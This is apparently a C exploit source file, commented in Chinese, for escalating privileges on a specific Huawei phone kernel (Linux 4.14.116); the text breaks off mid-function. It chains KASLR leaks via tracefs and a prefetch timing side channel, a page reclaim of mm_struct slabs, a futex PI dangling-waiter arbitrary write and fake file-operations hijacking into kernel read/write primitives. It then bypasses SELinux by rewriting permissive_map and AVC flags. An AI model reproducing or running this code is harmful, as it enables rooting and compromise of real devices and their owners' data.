/*
 * stage34.c — NOH-AN01 (Kirin 9000, Linux 4.14.116) 阶段 3 + 4
 *
 *   1) KernelSnitch 侧信道泄漏本进程 mm_struct 地址（同阶段 2）
 *   2) 释放 mm_struct slab 页(order-3) → unix socket 的 skb 分片页(order-3)回收
 *      → 页内放伪造对象：fake_lock / fake_w0 / fake_task / fake_fops / SCRATCH
 *   3) futex PI 两次 requeue 造“悬空 waiter”（4.14: struct rt_mutex_waiter = 0x50 字节）
 *   4) pselect6 栈伪造（4.14 几何，全部从镜像反汇编核对）：
 *        SyS_pselect6 帧 0xa0 → core_sys_select 帧 0x1c0，stack_fds = sp+0x50 = S-0x210
 *        do_futex 里悬空 rt_mutex_waiter = S-0x1d0 = stack_fds + 0x40
 *        nfds=320 → 每张位图 0x28 字节：
 *          in      @ S-0x210 (= waiter-0x40)
 *          out     @ S-0x1e8 (= waiter-0x18) → out[3] = waiter+0x00, out[4] = waiter+0x08
 *          ex      @ S-0x1c0 (= waiter+0x10) → ex[0..4] = waiter+0x10..waiter+0x38
 *          res_in  @ S-0x198 (= waiter+0x38) ← do_select 用 in 位图∩fd就绪 算出
 *                  → 正好写成 waiter->lock / prio / deadline（并且会回写到用户缓冲区可自检）
 *   5) sched_setattr(waiter_tid, SCHED_OTHER, nice 0->1)
 *      → __sched_setscheduler → rt_mutex_adjust_pi → rt_mutex_adjust_prio_chain
 *      → rt_mutex_dequeue → rb_erase_cached(&waiter->tree_entry) → 任意写 8 字节
 *   6) 写目标 = payload 页自身的 SCRATCH 槽（不需要 KASLR slide）：
 *      写成功 → 收包读回看到 *SCRATCH == fake_fops（且 fake_fops+8 被写成 target）
 *
 * 环境变量（可选）：
 *   STAGE34_NO_TRIGGER=1     只跑回收 + futex 链 + 栈伪造 + 清理，不触发 sched_setattr（安全自检）
 *   STAGE34_ABSORB_PAGES=N   order-3 吸收上限（默认 8192）
 *   STAGE34_RECLAIM_WANT=N   回收发送次数（默认 24）
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <linux/futex.h>
#include <sys/epoll.h>
#include <sys/eventfd.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
#define KERNELSNITCH_IDENTITY_END   0xffffffffc0000000ULL
#include "ks/kernelsnitch.h"

#ifndef __NR_sched_setattr
#define __NR_sched_setattr 274
#endif

/* v18: KernelSU LKM 加载所需 syscall / keyctl 常量（arm64） */
#ifndef __NR_init_module
#define __NR_init_module 105
#endif
#ifndef __NR_add_key
#define __NR_add_key 217
#endif
#ifndef __NR_keyctl
#define __NR_keyctl 219
#endif
#ifndef KEYCTL_JOIN_SESSION_KEYRING
#define KEYCTL_JOIN_SESSION_KEYRING 1
#endif
#ifndef KEY_SPEC_SESSION_KEYRING
#define KEY_SPEC_SESSION_KEYRING (-3)
#endif
#define OFF_BUILTIN_TRUSTED_KEYS 0x030e4880ULL   /* certs/system_keyring.c: static struct key *builtin_trusted_keys */

/* ===================== 4.14.116 目标参数 ===================== */
#define MM_SZ_414        0x3c0ULL      /* /proc/slabinfo: mm_struct 960B, 34/slab, order 3 */
#define MM_ORDER_414     3
#define ORDER3_SIZE      (4096UL << MM_ORDER_414)   /* 0x8000 */
#define SKB_SEND_SIZE    (ORDER3_SIZE * 2)          /* 0x10000 */
#define SKB_DATA_DELTA   (-0xe80LL)                 /* payload_base = page_base - 0xe80 */
#define KSNITCH_COLLISIONS 8

/* payload 页内偏移（必须落在 [0xe80, 0x8000) 才会进入 skb 的 order-3 分片页） */
#define FOPS_OFF       0x1000UL
#define LOCK_OFF       0x1350UL
#define W0_OFF         0x2220UL
#define SCRATCH_OFF    0x3000UL
#define FAKE_TASK_OFF  0x3200UL

/* struct task_struct (4.14 反汇编实测) */
#define TS_USAGE_OFF          0x28
#define TS_PRIO_OFF           0x130
#define TS_PI_LOCK_OFF        0xa60
#define TS_PI_WAITERS_OFF     0xa80
#define TS_PI_LEFTMOST_OFF    0xa88
#define TS_PI_TOP_TASK_OFF    0xa90
#define TS_PI_BLOCKED_ON_OFF  0xa98

/* struct rt_mutex (4.14: DEBUG_SPINLOCK → wait_lock 0x18 字节) */
#define RTM_WAIT_LOCK     0x00
#define RTM_WAITERS_NODE  0x18
#define RTM_WAITERS_LEFT  0x20
#define RTM_OWNER         0x28
#define SPINLOCK_MAGIC    0xdead4eadU
#define SPINLOCK_OWNER_INIT 0xffffffffffffffffULL

/* struct rt_mutex_waiter (4.14, size 0x50) */
#define WTR_TREE_PC       0x00
#define WTR_TREE_RIGHT    0x08
#define WTR_TREE_LEFT     0x10
#define WTR_PI_TREE_PC    0x18
#define WTR_TASK          0x30
#define WTR_LOCK          0x38
#define WTR_PRIO          0x40
#define WTR_DEADLINE      0x48

/* 伪造 waiter 的 prio：必须 != task->prio(120→121)，且 > fake_w0->prio(100)。
 * 4 个字节都非 0 才方便在 pselect 位图里让相应 fd 就绪（0x01010182：bits 1,7,8,16,24）。 */
#define STAMP_WAITER_PRIO 0x01010182U
#define FAKE_W0_PRIO      100
#define FAKE_TASK_PRIO_X  120

/* 回收 socket */
#define SKB_RECLAIM_PAIRS 8
#define ORDER3_HOLD_PAIRS_MAX 4000

/* pselect 布局 */
#define PSELECT_NFDS 320
#define PSELECT_WORDS 5

static void LOG(const char *fmt, ...);

/* ===================== 阶段 1：tracefs raw 记录泄漏 KASLR slide ===================== */
#define SLIDE_LINK_BASE  0xffffff8008080000ULL
#define SLIDE_IMAGE_ETEXT 0x1e10000ULL
#define SLIDE_LIMIT      (128ULL << 30)
#define SLIDE_ALIGN      (2ULL << 20)
#define TRACEFS          "/sys/kernel/debug/tracing"

/* 相对 _text 的偏移（4.14.116，见 target_pack.h） */
#define OFF_ASHMEM_MISC_FOPS    0x02e65978ULL  /* &ashmem_misc.fops (= ashmem_misc+0x10) */
#define OFF_ASHMEM_FOPS         0x01f4ad68ULL
#define OFF_CONFIGFS_READ_FILE  0x01ddd384ULL  /* thunk */
#define OFF_CONFIGFS_WRITE_BIN  0x01dde4e8ULL  /* thunk */
#define OFF_ASHMEM_IOCTL        0x01dd20f4ULL  /* thunk */
#define OFF_ASHMEM_MMAP         0x01dd2334ULL  /* thunk */
#define OFF_ASHMEM_OPEN         0x01ddee48ULL  /* thunk */
#define OFF_ASHMEM_RELEASE      0x01ddee4cULL  /* thunk */
#define OFF_LINUX_BANNER        0x01e216b1ULL
#define OFF_INIT_TASK           0x02d2b580ULL
#define OFF_INIT_CRED           0x02d3cd48ULL
#define OFF_PER_CPU_OFFSET      0x02d1a690ULL
#define OFF_ENTRY_TASK          0x02992070ULL
#define OFF_TASK_REAL_CRED      0x970
#define OFF_TASK_CRED           0x978
#define OFF_HKIP_UID_BITS       0x03186000ULL
#define OFF_HKIP_GID_BITS       0x03187000ULL

/* 阶段 6 v11：SELinux policydb.permissive_map（4.14.116，反汇编核对：
 *   security_compute_av.cfi 0x735c0c: [policydb+0x1c0]=node, +0x1c8=highbit，内联 ebitmap_get_bit
 *   ebitmap_node: next@0, maps[6]@8..0x37, startbit@0x38；EBITMAP_SIZE=0x180(384) */
#define OFF_POLICYDB            0x03105d80ULL
#define OFF_POLICYDB_PERM_NODE  (OFF_POLICYDB + 0x1c0ULL)
#define OFF_POLICYDB_PERM_HI    (OFF_POLICYDB + 0x1c8ULL)
#define POL_NODE_OFF            0x5000UL   /* payload 页内空闲区 */
#define POL_NODES               8          /* 8*384=3072 > 本机最大 type 2671 */

static uint64_t g_slide, g_text;
/* SELinux 有效模式控制（permissive_map 热切换）：root daemon 用于 App 切换与状态查询 */
static uintptr_t payload_base;
static uint64_t g_selinux_orig_node = 0;
static uint32_t g_selinux_orig_hi = 0;
static int g_selinux_perm_armed = 0;

struct s_gp {
  char name[80];
  unsigned long long key;
  unsigned long off;
  int pid;
  unsigned long long delay;
  int used;
};
struct s_rr { int pid; unsigned long long caller; unsigned long long delay; };

static const struct { const char *name; unsigned long off; } slide_known[] = {
  {"worker_thread", 0x11e89c},
  {"rcu_gp_kthread", 0x1df024},
  {"wait_on_page_bit", 0x2e7bf0},
  {"SyS_mprotect", 0x364430},
  {"SyS_madvise", 0x3722e0},
  {"blk_execute_rq", 0x7b4f94},
  {"kbase_instr_hwcnt_wait_for_dump", 0xb41d2c},
  {"kbase_pm_protected_mode_disable", 0xb491c4},
  {"pm_schedule_suspend", 0xb6ee5c},
  {"rpm_resume", 0xb704d0},
  {"i2c_dw_xfer", 0xbdd858},
  {"binder_alloc_new_buf", 0x11066e8},
  {"hisi_adc_send_wait", 0x11f0fb0},
  {"hisi_mbox_task_send_sync", 0x11f1e78},
  {"hrtimer_nanosleep", 0x1f07cc},
  {"SyS_nanosleep", 0x1f08d8},
  {"pipe_read", 0x3d3194},
};
#define SLIDE_NKNOW ((int)(sizeof(slide_known) / sizeof(slide_known[0])))

static int tr_write(const char *path, const char *s) {
  int fd = open(path, O_WRONLY | O_CLOEXEC);
  if (fd < 0) return -1;
  ssize_t r = write(fd, s, strlen(s));
  close(fd);
  return r < 0 ? -1 : 0;
}

static char *tr_slurp(const char *path, size_t *out_len) {
  int fd = open(path, O_RDONLY | O_CLOEXEC | O_NONBLOCK);
  if (fd < 0) return NULL;
  size_t cap = 1 << 16, len = 0;
  char *buf = malloc(cap);
  if (!buf) { close(fd); return NULL; }
  for (;;) {
    if (len + 4096 > cap) {
      if (cap > (8u << 20)) break;
      cap *= 2;
      char *nb = realloc(buf, cap);
      if (!nb) break;
      buf = nb;
    }
    ssize_t n = read(fd, buf + len, cap - len - 1);
    if (n <= 0) break;
    len += (size_t)n;
  }
  close(fd);
  buf[len] = 0;
  if (out_len) *out_len = len;
  return buf;
}

static int slide_parse_text(char *text, struct s_gp *gp, int maxgp) {
  int n = 0;
  char *save = NULL;
  for (char *line = strtok_r(text, "\n", &save); line; line = strtok_r(NULL, "\n", &save)) {
    char *p = strstr(line, "sched_blocked_reason: pid=");
    if (!p) continue;
    int pid = 0, iowait = 0;
    char name[80] = {0};
    unsigned long off = 0, size = 0;
    unsigned long long delay = 0;
    if (sscanf(p, "sched_blocked_reason: pid=%d iowait=%d caller=%79[^+]+0x%lx/%lx delay=%llu",
               &pid, &iowait, name, &off, &size, &delay) != 6)
      continue;
    if (n >= maxgp) break;
    memset(&gp[n], 0, sizeof(gp[n]));
    gp[n].pid = pid; gp[n].off = off; gp[n].delay = delay;
    snprintf(gp[n].name, sizeof(gp[n].name), "%s", name);
    n++;
  }
  return n;
}

static int leak_slide(uint64_t *out_slide) {
  static struct s_gp gp[2048];
  static struct s_rr rr[4096];
  for (int round = 0; round < 4; round++) {
    tr_write(TRACEFS "/tracing_on", "0\n");
    tr_write(TRACEFS "/trace", "\n");
    if (tr_write(TRACEFS "/events/sched/sched_blocked_reason/enable", "1\n") < 0) {
      LOG("[-] slide: cannot enable sched_blocked_reason errno=%d", errno);
      return 0;
    }
    tr_write(TRACEFS "/tracing_on", "1\n");
    usleep(400 * 1000);
    tr_write(TRACEFS "/tracing_on", "0\n");
    tr_write(TRACEFS "/events/sched/sched_blocked_reason/enable", "0\n");

    size_t tlen = 0;
    char *text = tr_slurp(TRACEFS "/trace", &tlen);
    int ngp = text ? slide_parse_text(text, gp, 2048) : 0;
    free(text);

    int nrr = 0;
    for (int c = 0; c < 16; c++) {
      char path[256];
      snprintf(path, sizeof(path), TRACEFS "/per_cpu/cpu%d/trace_pipe_raw", c);
      size_t len = 0;
      char *buf = tr_slurp(path, &len);
      if (!buf) continue;
      size_t i = 0;
      while (i + 44 <= len && nrr < 4096) {
        unsigned short t = (unsigned char)buf[i] | ((unsigned char)buf[i + 1] << 8);
        if (t == 51 && (unsigned char)buf[i + 2] < 0x40) {
          int pid; unsigned long long caller, delay;
          memcpy(&pid, buf + i + 8, 4);
          memcpy(&caller, buf + i + 16, 8);
          memcpy(&delay, buf + i + 32, 8);
          if (caller >= 0xffffff8000000000ULL && pid > 0 && pid < (1 << 22)) {
            rr[nrr].pid = pid; rr[nrr].caller = caller; rr[nrr].delay = delay;
            nrr++;
            i += 44;
            continue;
          }
        }
        i++;
      }
      free(buf);
    }
    LOG("[*] slide round %d: text=%d raw=%d", round, ngp, nrr);
    if (ngp < 1 || nrr < 1) continue;

    int matched = 0;
    for (int i = 0; i < ngp; i++) {
      for (int j = 0; j < nrr; j++) {
        if (rr[j].pid == gp[i].pid && (rr[j].delay >> 10) == gp[i].delay) {
          gp[i].key = rr[j].caller - gp[i].off;
          matched++;
          rr[j].pid = -1;
          break;
        }
      }
    }
    int good = 0;
    for (int i = 0; i < ngp; i++) {
      if (!gp[i].key) continue;
      int ok = 1;
      for (int j = i + 1; j < ngp; j++)
        if (gp[j].key && strcmp(gp[j].name, gp[i].name) == 0 && gp[j].key != gp[i].key) { ok = 0; break; }
      if (ok) { gp[i].used = 1; good++; }
    }
    unsigned long long best_slide = 0; long long best_val = -1;
    int best_score = 0, best_kok = 0, best_kbad = 0;
    for (unsigned long long sl = 0; sl < SLIDE_LIMIT; sl += SLIDE_ALIGN) {
      int score = 0, kok = 0, kbad = 0;
      for (int i = 0; i < ngp; i++) {
        if (!gp[i].used) continue;
        unsigned long long sym = gp[i].key - SLIDE_LINK_BASE - sl;
        if (!(sym >= 0x1000 && sym < SLIDE_IMAGE_ETEXT && (sym & 3) == 0)) continue;
        score++;
        for (int k = 0; k < SLIDE_NKNOW; k++) {
          if (strcmp(slide_known[k].name, gp[i].name) == 0) {
            if (slide_known[k].off == sym) kok++; else kbad++;
            break;
          }
        }
      }
      long long val = -(long long)kbad * 100000000LL + (long long)kok * 100000LL + score;
      if (val > best_val) { best_val = val; best_slide = sl; best_score = score; best_kok = kok; best_kbad = kbad; }
    }
    LOG("[*] slide: matched=%d valid=%d cand=%llx score=%d kok=%d kbad=%d",
        matched, good, best_slide, best_score, best_kok, best_kbad);
    if (best_kok >= 1 && best_kbad == 0 && best_score >= 3) {
      *out_slide = best_slide;
      return 1;
    }
    tr_write(TRACEFS "/trace", "\n");
  }
  return 0;
}

/* ===================== 阶段 5：fake fops 劫持 + configfs kRead/kWrite ===================== */
static int g_rwfd = -1;
static volatile int g_milestone;

#define ASH_PREFIX_LEN 11
/* ===== 阶段 1（备用）：prefetch 侧信道泄漏 KASLR slide（app 域无 tracefs 权限时用） =====
 * 原理：EL0 的 PRFM 不触发异常，但对已映射/未映射内核 VA 的页表遍历耗时不同。
 * 全 128GB KIMAGE 窗口 2MB 步长扫描：内核镜像（image_size=0x34d8000）对应的连续块耗时显著低
 * （实测 4 tests：真实镜像区间 = 最长低耗时连续段 run=20，其余固定映射区 <=16）。
 * 镜像起始 = 首个低块 B0 - 0x180000（因为 image_start 在 2MB 块内固定偏移 0x80000）。
 * slide = image_start - 0xffffff8008080000。
 * 实测 3 个不同 boot 与 tracefs 基准完全一致。 */
static inline uint64_t pf_tick(void) { uint64_t v; __asm__ volatile("mrs %0, cntvct_el0" : "=r"(v)); return v; }
static inline void pf_prfm(uint64_t a) { __asm__ volatile("prfm pldl1keep, [%0]" :: "r"(a)); }
static int pf_probe(uint64_t a, int reps) {
  uint64_t t0 = pf_tick();
  for (int i = 0; i < reps; i++) pf_prfm(a);
  return (int)(pf_tick() - t0);
}
static int leak_slide_prefetch_once(uint64_t *out_slide, int *dbg_med, int *dbg_run, int *dbg_low) {
  const int REPS = 4096, PASSES = 3;
  const uint64_t lo = 0xffffff8000000000ULL, hi = 0xffffffa000000000ULL, step = 0x200000ULL;
  const size_t n = (size_t)((hi - lo) / step);
  int *best = malloc(n * sizeof(int));
  if (!best) return 0;
  for (size_t i = 0; i < n; i++) best[i] = 1 << 30;
  pin_to_core(0);
  for (int pass = 0; pass < PASSES; pass++) {
    for (size_t i = 0; i < n; i++) {
      int t = pf_probe(lo + (uint64_t)i * step, REPS);
      if (t < best[i]) best[i] = t;
      if ((i & 1023) == 0) sched_yield();
    }
  }
  int hist[2048]; memset(hist, 0, sizeof(hist));
  size_t cnt = 0;
  for (size_t i = 0; i < n; i++) { int v = best[i]; if (v < 0) v = 0; if (v > 2047) v = 2047; hist[v]++; }
  int med = 0;
  for (int v = 0; v < 2048; v++) { cnt += (size_t)hist[v]; if (cnt >= n / 2) { med = v; break; } }
  int thr = med / 2;
  int lowcnt = 0;
  for (size_t i = 0; i < n; i++) if (best[i] <= thr) lowcnt++;
  int bestlen = 0, cur = 0; size_t beststart = 0, start = 0;
  for (size_t i = 0; i < n; i++) {
    if (best[i] <= thr) {
      if (!cur) start = i;
      cur++;
      if (cur > bestlen) { bestlen = cur; beststart = start; }
    } else cur = 0;
  }
  free(best);
  if (dbg_med) *dbg_med = med;
  if (dbg_run) *dbg_run = bestlen;
  if (dbg_low) *dbg_low = lowcnt;
  if (bestlen < 10 || bestlen > 40) return 0;   /* 干净实测镜像段 run=20；过短/过长都视为噪声 */
  if (lowcnt > 1200) return 0;
  if (med < 30) return 0;
  uint64_t B0 = lo + (uint64_t)beststart * step;
  uint64_t slide = B0 - 0x180000ULL - 0xffffff8008080000ULL;
  if (slide >= (128ULL << 30)) return 0;
  if (slide & 0x1fffffULL) return 0;
  LOG("[*] prefetch scan ok: median=%d thr=%d run=%d low=%d B0=%016llx candidate=%016llx",
      med, thr, bestlen, lowcnt, (unsigned long long)B0, (unsigned long long)slide);
  *out_slide = slide;
  return 1;
}

static int leak_slide_prefetch(uint64_t *out_slide) {
  for (int attempt = 0; attempt < 6; attempt++) {
    int med = 0, run = 0, low = 0;
    if (leak_slide_prefetch_once(out_slide, &med, &run, &low)) return 1;
    LOG("[!] prefetch attempt %d rejected (median=%d run=%d low=%d), retry...", attempt, med, run, low);
    usleep(1200000);
  }
  return 0;
}

#define CFG_PAGE_OFF        0x10
#define CFG_MUTEX_OFF       0x20
#define CFG_NEEDS_FILL_OFF  0x60
#define CFG_WRITE_FLAG_OFF  0x64
#define CFG_READ_FLAG_OFF   0x65
#define CFG_BIN_BUFFER_OFF  0x68
#define CFG_BIN_SIZE_OFF    0x70
#define CFG_CB_MAX_OFF      0x74
#define CFG_BIN_WINDOW      0x02020202U
#define ASHMEM_SET_NAME     0x41007701UL

static void cfg_put64(unsigned char *b, size_t asma_off, uint64_t v) {
  memcpy(b + asma_off - ASH_PREFIX_LEN, &v, 8);
}
static void cfg_put32(unsigned char *b, size_t asma_off, uint32_t v) {
  memcpy(b + asma_off - ASH_PREFIX_LEN, &v, 4);
}

static int cfg_init_blob(unsigned char *blob) {
  memset(blob, 1, 128);
  memset(blob + (CFG_MUTEX_OFF - ASH_PREFIX_LEN), 0, CFG_NEEDS_FILL_OFF - CFG_MUTEX_OFF);
  return 0;
}

/* SET_NAME 按 C 字符串拷贝（遇 0 截断）；先整段用 1 填零位，再从高到低逐位补 0 */
static int cfg_set_name_blob(int fd, const unsigned char *blob, size_t len) {
  unsigned char name[256];
  for (size_t i = 0; i < len; i++) name[i] = blob[i] ? blob[i] : 1;
  name[len] = 0;
  if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return -1;
  for (size_t i = len; i > 0; i--) {
    if (blob[i - 1] != 0) continue;
    for (size_t j = 0; j + 1 < i; j++) name[j] = blob[j] ? blob[j] : 1;
    name[i - 1] = 0;
    if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return -1;
  }
  return 0;
}

static int cfg_window(uintptr_t target, uintptr_t *base, off_t *pos) {
  uintptr_t selected = target & ~(uintptr_t)0xffffffUL;
  if (((selected >> 24) & 0xff) == 0) {
    if (selected < 0x1000000UL) return -1;
    selected -= 0x1000000UL;
  }
  if (!selected) return -1;
  if (target < selected || target - selected >= (uintptr_t)CFG_BIN_WINDOW) return -1;
  *base = selected;
  *pos = (off_t)(target - selected);
  return 0;
}

static ssize_t noh_kread(int fd, uintptr_t target, void *data, size_t len) {
  unsigned char blob[128];
  uintptr_t base; off_t pos;
  if (cfg_window(target, &base, &pos)) { errno = E2BIG; return -1; }
  if ((uint64_t)pos + len > CFG_BIN_WINDOW) { errno = E2BIG; return -1; }
  cfg_init_blob(blob);
  cfg_put64(blob, CFG_PAGE_OFF, base);
  cfg_put32(blob, CFG_NEEDS_FILL_OFF, 0);
  if (cfg_set_name_blob(fd, blob, sizeof(blob)) != 0) return -1;
  return pread(fd, data, len, pos);
}

static ssize_t noh_kwrite(int fd, uintptr_t target, const void *data, size_t len) {
  unsigned char blob[128];
  uintptr_t base; off_t pos;
  if (cfg_window(target, &base, &pos)) { errno = E2BIG; return -1; }
  if ((uint64_t)pos + len > CFG_BIN_WINDOW) { errno = E2BIG; return -1; }
  cfg_init_blob(blob);
  blob[CFG_WRITE_FLAG_OFF - ASH_PREFIX_LEN] = 0;
  blob[CFG_READ_FLAG_OFF - ASH_PREFIX_LEN] = 0;
  cfg_put64(blob, CFG_BIN_BUFFER_OFF, base);
  cfg_put32(blob, CFG_BIN_SIZE_OFF, CFG_BIN_WINDOW);
  cfg_put32(blob, CFG_CB_MAX_OFF, 0);
  if (cfg_set_name_blob(fd, blob, sizeof(blob)) != 0) return -1;
  return pwrite(fd, data, len, pos);
}

/* ===================== 运行时 SELinux 有效模式切换（policydb.permissive_map） =====================
 * 说明：NOH 4.14.116 内核未启用 CONFIG_SECURITY_SELINUX_DEVELOP / DISABLE，
 *       selinux_enforcing 在编译期被宏展开为常量 1，sel_write_enforce/sel_write_disable 均为 NULL，
 *       因此 /sys/fs/selinux/{enforce,disable} 的 write 永远返回 -EINVAL（setenforce 无效）。
 *       当前 root 链通过 policydb.permissive_map 把全部 type 置为 permissive 来绕过 AVC；
 *       这里用同一原语控制“有效模式”：armed=Permissive，恢复原始 permissive_map + 清 AVC
 *       AVD_FLAGS_PERMISSIVE 位=Enforcing。仅改变 SELinux 决策，不改内核只读常量。
 */
static void noh_selinux_write_state_file(void) {
  const char *tmp = "/data/local/tmp/.noh_selinux_state.tmp";
  const char *dst = "/data/local/tmp/.noh_selinux_state";
  int fd = open(tmp, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
  if (fd >= 0) {
    const char *str = g_selinux_perm_armed ? "Permissive\n" : "Enforcing\n";
    ssize_t w = write(fd, str, strlen(str)); (void)w;
    close(fd);
    chmod(tmp, 0644);
    rename(tmp, dst);
    chmod(dst, 0644);
  }
}

static uint32_t g_selinux_keep_shell_type = 0;
static uint32_t g_selinux_keep_app_type = 0;
static uint32_t g_selinux_keep_sids[64];
static int g_selinux_keep_sid_n = 0;

static int noh_selinux_type_name(uint32_t type, char *out, size_t cap) {
  if (!out || cap < 2 || type < 1) return -1;
  uint64_t tbl_type = 0;
  if (noh_kread(g_rwfd, (uintptr_t)(g_text + OFF_POLICYDB + 0x98 + 0x08), &tbl_type, 8) != 8 ||
      tbl_type < 0xffffff8000000000ULL) return -1;
  uint64_t np = 0;
  if (noh_kread(g_rwfd, (uintptr_t)(tbl_type + (uint64_t)(type - 1) * 8), &np, 8) != 8 ||
      np < 0xffffff8000000000ULL) return -1;
  memset(out, 0, cap);
  if (noh_kread(g_rwfd, (uintptr_t)np, out, cap - 1) <= 0) return -1;
  out[cap - 1] = 0;
  return 0;
}

static int noh_selinux_resolve_keep_types(void) {
  const char *want_shell = "shell";
  const char *want_app = "untrusted_app_27";
  char nm[80];
  g_selinux_keep_shell_type = 0;
  g_selinux_keep_app_type = 0;
  /* 已知 NOH 策略值：shell=1153、untrusted_app_27=1183；先校验，策略变更时回退全表扫描 */
  if (noh_selinux_type_name(1153, nm, sizeof(nm)) == 0 && strcmp(nm, want_shell) == 0)
    g_selinux_keep_shell_type = 1153;
  if (noh_selinux_type_name(1183, nm, sizeof(nm)) == 0 && strcmp(nm, want_app) == 0)
    g_selinux_keep_app_type = 1183;
  if (!g_selinux_keep_shell_type || !g_selinux_keep_app_type) {
    for (uint32_t t = 1; t <= 2671; t++) {
      if (noh_selinux_type_name(t, nm, sizeof(nm)) != 0) continue;
      if (!g_selinux_keep_shell_type && strcmp(nm, want_shell) == 0) g_selinux_keep_shell_type = t;
      if (!g_selinux_keep_app_type && strcmp(nm, want_app) == 0) g_selinux_keep_app_type = t;
      if (g_selinux_keep_shell_type && g_selinux_keep_app_type) break;
    }
  }
  return (g_selinux_keep_shell_type && g_selinux_keep_app_type) ? 0 : -1;
}

static void noh_selinux_collect_keep_sids(void) {
  g_selinux_keep_sid_n = 0;
  uint64_t htab = 0;
  if (noh_kread(g_rwfd, (uintptr_t)(g_text + 0x03105f78ULL), &htab, 8) != 8 ||
      htab < 0xffffff8000000000ULL) return;
  for (int b = 0; b < 128; b++) {
    uint64_t node = 0;
    if (noh_kread(g_rwfd, (uintptr_t)(htab + (uint64_t)b * 8), &node, 8) != 8) continue;
    int guard = 0;
    while (node >= 0xffffff8000000000ULL && guard++ < 8000) {
      uint64_t nd[11];
      memset(nd, 0, sizeof(nd));
      if (noh_kread(g_rwfd, (uintptr_t)node, nd, sizeof(nd)) != (ssize_t)sizeof(nd)) break;
      uint32_t sid = (uint32_t)(nd[0] & 0xffffffffULL);
      uint32_t type = (uint32_t)(nd[2] & 0xffffffffULL);
      if (type == g_selinux_keep_shell_type || type == g_selinux_keep_app_type) {
        int exists = 0;
        for (int i = 0; i < g_selinux_keep_sid_n; i++) if (g_selinux_keep_sids[i] == sid) { exists = 1; break; }
        if (!exists && g_selinux_keep_sid_n < (int)(sizeof(g_selinux_keep_sids) / sizeof(g_selinux_keep_sids[0])))
          g_selinux_keep_sids[g_selinux_keep_sid_n++] = sid;
      }
      node = nd[10];
    }
  }
}

static int noh_selinux_is_keep_sid(uint32_t sid) {
  for (int i = 0; i < g_selinux_keep_sid_n; i++) if (g_selinux_keep_sids[i] == sid) return 1;
  return 0;
}

static int noh_selinux_patch_avc(int permissive, int *out_nodes, int *out_patched, int *out_bad) {
  int fd = g_rwfd;
  *out_nodes = 0; *out_patched = 0; *out_bad = 0;
  if (fd < 0) return -1;
  /* 4.14 avc_lookup：avc_cache.slots[512] @ g_text+0x030fd0b8；
   * avc_node: ssid@0 tsid@4 tclass@8 avd.allowed@0xc avd.flags@0x10 -> node+0x1c
   *           list.next@0x28；bit0=AVD_FLAGS_PERMISSIVE */
  uintptr_t avc_slots = (uintptr_t)(g_text + 0x030fd0b8ULL);
  uint64_t slots[512];
  memset(slots, 0, sizeof(slots));
  if (noh_kread(fd, avc_slots, slots, sizeof(slots)) != (ssize_t)sizeof(slots)) return -1;
  int nodes = 0, patched = 0, bad = 0;
  for (int i = 0; i < 512; i++) {
    uint64_t p = slots[i];
    int guard = 0;
    while (p && guard++ < 2048) {
      uint64_t node = p - 0x28;
      unsigned char nb[0x40];
      if (noh_kread(fd, (uintptr_t)node, nb, sizeof(nb)) != (ssize_t)sizeof(nb)) { bad++; break; }
      uint32_t fl = 0, ssid = 0;
      memcpy(&fl, nb + 0x1c, 4);
      memcpy(&ssid, nb + 0, 4);
      nodes++;
      int want = permissive ? 1 : (noh_selinux_is_keep_sid(ssid) ? 1 : 0);
      uint32_t nf = want ? (fl | 1u) : (fl & ~1u);
      if (nf != fl) {
        if (noh_kwrite(fd, (uintptr_t)(node + 0x1c), &nf, 4) == 4) patched++; else bad++;
      }
      uint64_t nextp = 0;
      memcpy(&nextp, nb + 0x28, 8);
      p = nextp;
    }
  }
  *out_nodes = nodes; *out_patched = patched; *out_bad = bad;
  return bad ? -1 : 0;
}

/* 把 fake permissive ebitmap 写入 payload 页，并更新 policydb.permissive_map 指针。
 * full=1: 覆盖 type 0..3071（有效 Permissive）。
 * full=0: 只覆盖 shell / untrusted_app_27（系统域 Enforcing，但保留 App/root 控制通道）。 */
static int noh_selinux_write_map(int full, char *msg, size_t cap) {
  uintptr_t pn_addr = (uintptr_t)(g_text + OFF_POLICYDB_PERM_NODE);
  uintptr_t ph_addr = (uintptr_t)(g_text + OFF_POLICYDB_PERM_HI);
  unsigned char nodes[POL_NODES * 64];
  memset(nodes, 0, sizeof(nodes));
  uint64_t node_ptr = (uint64_t)(payload_base + POL_NODE_OFF);
  uint32_t hi = POL_NODES * 384 + 64;
  if (full) {
    for (int i = 0; i < POL_NODES; i++) {
      unsigned char *np = nodes + i * 64;
      uint64_t next = (i + 1 < POL_NODES) ? (uint64_t)(payload_base + POL_NODE_OFF + (uintptr_t)((i + 1) * 64)) : 0;
      memcpy(np + 0, &next, 8);
      for (int j = 0; j < 6; j++) { uint64_t fullmap = ~0ULL; memcpy(np + 8 + j * 8, &fullmap, 8); }
      uint32_t sb = (uint32_t)(i * 384);
      memcpy(np + 0x38, &sb, 4);
    }
    if (noh_kwrite(g_rwfd, payload_base + POL_NODE_OFF, nodes, sizeof(nodes)) != (ssize_t)sizeof(nodes)) {
      snprintf(msg, cap, "NOH_SELINUX_FAIL write_nodes");
      return -1;
    }
  } else {
    if (noh_selinux_resolve_keep_types() != 0) {
      snprintf(msg, cap, "NOH_SELINUX_FAIL resolve_types");
      return -1;
    }
    uint32_t types[2] = { g_selinux_keep_shell_type, g_selinux_keep_app_type };
    uint32_t bases[2] = { 0, 0 }; int nb = 0;
    for (int i = 0; i < 2; i++) {
      uint32_t b0 = (types[i] / 384) * 384;
      int seen = 0; for (int j = 0; j < nb; j++) if (bases[j] == b0) seen = 1;
      if (!seen && nb < 2) bases[nb++] = b0;
    }
    for (int i = 0; i < nb; i++) {
      unsigned char *np = nodes + i * 64;
